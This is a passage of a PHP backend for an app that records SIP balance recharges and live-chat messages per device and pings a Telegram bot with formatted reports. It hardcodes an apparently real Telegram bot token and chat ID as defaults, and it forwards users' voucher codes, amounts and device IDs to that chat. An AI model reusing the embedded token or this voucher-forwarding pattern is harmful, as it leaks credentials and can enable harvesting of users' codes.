                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            $tgRelayed = ($httpCode >= 200 && $httpCode < 300);
        }
    }

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'balance_recharge') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $method = substr(trim((string)($input['method'] ?? 'Voucher / Top-Up')), 0, 80);
    $voucherRef = substr(trim((string)($input['voucher_ref'] ?? '')), 0, 120);
    $amount = substr(trim((string)($input['amount'] ?? '')), 0, 40);
    $currency = substr(trim((string)($input['currency'] ?? '')), 0, 16);
    $note = substr(trim((string)($input['note'] ?? '')), 0, 180);
    $sipAccount = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $netInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $alreadyDelivered = !empty($input['already_delivered']);

    $tgRelayed = $alreadyDelivered;
    if (!$alreadyDelivered && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'recharge');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $html = "💳 <b>REPORT {$ser} • SIP BALANCE RECHARGE</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>SIP Account:</b> <code>" . htmlspecialchars($sipAccount ?: 'N/A', ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "🏷️ <b>Method:</b> " . htmlspecialchars($method, ENT_QUOTES, 'UTF-8') . "\n"
                . "🔑 <b>Voucher / Ref:</b> <code>" . htmlspecialchars($voucherRef, ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "💵 <b>Amount:</b> <b>" . htmlspecialchars(trim("{$amount} {$currency}"), ENT_QUOTES, 'UTF-8') . "</b>\n"
                . ($note !== '' ? ("📝 <b>Note:</b> " . htmlspecialchars($note, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($netInfo !== '' ? ("📶 <b>Network:</b> " . htmlspecialchars($netInfo, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            $tgRelayed = ($httpCode >= 200 && $httpCode < 300);
        }
    }

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'chat_fetch') {
    $markRead = !isset($input['mark_read']) || !empty($input['mark_read']);
    if ($markRead) {
        $pdo->prepare("UPDATE live_chat_messages SET is_read_by_user = 1 WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0")
            ->execute([$deviceId]);
    }
    $stmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id DESC LIMIT 120');
    $stmt->execute([$deviceId]);
    $rows = array_reverse($stmt->fetchAll());
    $formatted = [];
    foreach ($rows as $row) {
        $formatted[] = format_chat_row($row, false);
    }
    $unreadStmt = $pdo->prepare("SELECT COUNT(*) FROM live_chat_messages WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0");
    $unreadStmt->execute([$deviceId]);

    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'unread_count' => (int)$unreadStmt->fetchColumn(),
        'messages' => $formatted,
    ]);
}

if ($action === 'chat_send') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $messageText = substr(trim((string)($input['message_text'] ?? '')), 0, 2500);
    $senderLabel = substr(trim((string)($input['sip_username'] ?? $input['device_model'] ?? 'User')), 0, 80);
    if ($senderLabel === '') {
        $senderLabel = 'User';
    }

    $uploadMeta = null;
    $uploadError = null;
    if (!empty($_FILES['file'])) {
        $uploadMeta = save_chat_upload($_FILES['file'], $uploadError);
        if ($uploadError !== null) {
            json_response(['ok' => false, 'error' => $uploadError], 400);
        }
    }

    if ($messageText === '' && $uploadMeta === null) {
        json_response(['ok' => false, 'error' => 'Message text or file attachment is required'], 400);
    }

    $ins = $pdo->prepare('
        INSERT INTO live_chat_messages (
            device_id, sender_role, sender_label, message_text,
            file_name, file_path, file_mime, file_size,
            is_read_by_admin, is_read_by_user, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 0, 1, ?)
    ');
    $ins->execute([
        $deviceId,
        'user',
        $senderLabel,
        $messageText,
        $uploadMeta['file_name'] ?? '',
        $uploadMeta['file_path'] ?? '',
        $uploadMeta['file_mime'] ?? '',
        $uploadMeta['file_size'] ?? 0,
        $now,
    ]);
    $msgId = (int)$pdo->lastInsertId();

    $rowStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE id = ? LIMIT 1');
    $rowStmt->execute([$msgId]);
    $savedRow = $rowStmt->fetch();

    // Instant Telegram Admin ping with sequential report serial & counter
    if (function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'chat');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $alertText = "💬 <b>REPORT {$ser} • LIVE CHAT SUPPORT</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>User:</b> " . htmlspecialchars($senderLabel, ENT_QUOTES, 'UTF-8') . "\n"
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . ($messageText !== '' ? ("📝 <b>Message:</b> " . htmlspecialchars(substr($messageText, 0, 350), ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($uploadMeta !== null ? ("📎 <b>Attachment:</b> " . htmlspecialchars($uploadMeta['file_name'], ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "╚══════════════════════════════╝\n"
                . "👉 Reply privately in Admin Control Panel → Live Chat.";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $alertText, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 6,
            ]);
            curl_exec($ch);
            curl_close($ch);
        }
    }

    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'message' => $savedRow ? format_chat_row($savedRow, false) : null,
    ]);
}

json_response(['ok' => false, 'error' => 'Unknown action'], 400);
